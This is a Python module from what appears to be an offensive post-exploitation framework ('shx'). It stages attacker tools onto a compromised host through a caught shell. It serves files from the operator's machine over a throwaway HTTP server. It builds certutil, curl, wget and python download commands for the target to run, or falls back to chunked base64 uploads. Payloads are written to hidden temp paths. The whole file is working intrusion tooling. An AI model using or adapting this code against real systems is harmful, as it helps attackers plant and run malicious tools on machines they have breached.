"""Tool delivery: get a local file onto the target using its own capabilities."""

from __future__ import annotations

import asyncio
import base64
import os
import secrets
from pathlib import Path

from ..config import Settings
from ..exec_engine import execute
from ..probe import probe
from ..session import Session
from ..util import detect_lhost
from .registry import Registry, Tool


def install_path(tool: Tool, session_id: str | None = None) -> str:
    """Remote path for the tool binary itself (never the output file)."""
    if tool.install_path:
        return tool.install_path
    prefix = f"{session_id}-" if session_id else ""
    if tool.os == "windows":
        return f"%TEMP%\\shx-{prefix}{tool.id}.exe"
    return f"/tmp/.shx-{prefix}{tool.id}"


class FileServer:
    """Tiny one-shot HTTP file server, bound only while a delivery is pending."""

    def __init__(self, port: int, host: str = "0.0.0.0") -> None:
        self.port = port
        self.host = host
        self._files: dict[str, Path] = {}
        self._server: asyncio.AbstractServer | None = None

    async def ensure_started(self) -> None:
        if self._server is not None:
            return
        self._server = await asyncio.start_server(self._handle, self.host, self.port)

    async def close(self) -> None:
        if self._server is not None:
            self._server.close()
            try:
                await asyncio.wait_for(self._server.wait_closed(), timeout=0.5)
            except Exception:
                pass
            self._server = None

    def register(self, path: Path) -> str:
        token = secrets.token_urlsafe(10)
        url_path = f"/{token}/{path.name}"
        self._files[url_path] = path
        return url_path

    async def _handle(
        self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter
    ) -> None:
        try:
            request = await reader.readline()
            if not request:
                return
            parts = request.decode("latin-1").split()
            path = parts[1] if len(parts) > 1 else "/"
            while True:
                line = await reader.readline()
                if line in (b"\r\n", b"\n", b""):
                    break
            file_path = self._files.get(path)
            if file_path is None or not file_path.exists():
                body = b"not found\n"
                writer.write(
                    b"HTTP/1.1 404 Not Found\r\nContent-Length: "
                    + str(len(body)).encode()
                    + b"\r\nConnection: close\r\n\r\n"
                    + body
                )
            else:
                data = file_path.read_bytes()
                writer.write(
                    b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
                    b"Content-Length: "
                    + str(len(data)).encode()
                    + b"\r\nConnection: close\r\n\r\n"
                    + data
                )
            await writer.drain()
        except Exception:
            pass
        finally:
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass


class Delivery:
    def __init__(self, settings: Settings, registry: Registry) -> None:
        self.settings = settings
        self.registry = registry
        self.server = FileServer(settings.arsenal_port)
        self._lock = asyncio.Lock()

    def lhost(self) -> str:
        return os.environ.get("SHX_LHOST") or self.settings.lhost or detect_lhost()

    async def deliver(self, session: Session, tool: Tool) -> dict:
        path = self.registry.local_path(tool)
        if not path.exists() or path.stat().st_size == 0:
            raise FileNotFoundError(
                f"{tool.id} is not synced; run `shx arsenal sync {tool.id}`"
            )
        dest = install_path(tool, session.id)
        return await self.deliver_file(session, path, dest)

    async def deliver_file(self, session: Session, path: Path, dest: str) -> dict:
        # A freshly caught shell has no capabilities yet; probing here keeps
        # uploads working without forcing the caller to remember `shx probe`.
        if not session.caps.probed:
            try:
                await probe(session)
            except Exception:
                pass

        async with self._lock:
            await self.server.ensure_started()
            url_path = self.server.register(path)

        base = f"http://{self.lhost()}:{self.settings.arsenal_port}{url_path}"
        caps = session.caps
        os_name = caps.os.lower()
        method: str

        if os_name.startswith("windows") or caps.has.get("certutil"):
            method = "certutil"
            cmd = f"certutil -urlcache -f {base} {dest}"
        elif caps.has.get("curl"):
            method = "curl"
            cmd = f"curl -fsSL {base} -o {dest}"
        elif caps.has.get("wget"):
            method = "wget"
            cmd = f"wget -q {base} -O {dest}"
        elif caps.has.get("python3"):
            method = "python3"
            cmd = f'python3 -c "import urllib.request; urllib.request.urlretrieve(\'{base}\', \'{dest}\')"'
        elif caps.has.get("python"):
            method = "python"
            cmd = f'python -c "import urllib; urllib.urlretrieve(\'{base}\', \'{dest}\')"'
        elif caps.has.get("base64") or not caps.probed:
            method = "base64"
            await self._base64_upload(session, path, dest)
            return {"method": method, "dest": dest, "bytes": path.stat().st_size}
        else:
            raise RuntimeError(
                "no delivery method available (need curl, wget, python, certutil or base64)"
            )

        result = await execute(
            session,
            cmd,
            timeout_ms=30_000,
            settle_ms=500,
            holder="shx",
            use_lease=False,
            quiet=True,
            budget=1024,
        )
        failed = result.state not in {"done", "idle"} or (
            result.exit_code is not None and result.exit_code != 0
        )
        if failed:
            if (
                not os_name.startswith("windows")
                and (caps.has.get("base64") or not caps.probed)
                and path.stat().st_size <= 1_500_000
            ):
                await self._base64_upload(session, path, dest)
                return {
                    "method": "base64",
                    "dest": dest,
                    "bytes": path.stat().st_size,
                }
            raise RuntimeError(f"delivery failed: state={result.state} {result.output[:200]}")

        return {"method": method, "dest": dest, "bytes": path.stat().st_size, "url": base}

    async def _base64_upload(self, session: Session, path: Path, dest: str) -> None:
        data = path.read_bytes()
        if len(data) > 1_500_000:
            raise RuntimeError("base64 fallback is limited to 1.5 MB; use curl/wget")
        encoded = base64.b64encode(data).decode("ascii")
        chunks = [encoded[i : i + 400] for i in range(0, len(encoded), 400)]
        lines = [f": > {dest}.b64"]
        lines += [f"printf '%s' '{chunk}' >> {dest}.b64" for chunk in chunks]
        lines.append(f"base64 -d {dest}.b64 > {dest} && rm -f {dest}.b64")
        await execute(
            session,
            "\n".join(lines),
            timeout_ms=60_000,
            settle_ms=800,
            holder="shx",
            use_lease=False,
            quiet=True,
            budget=512,
        )
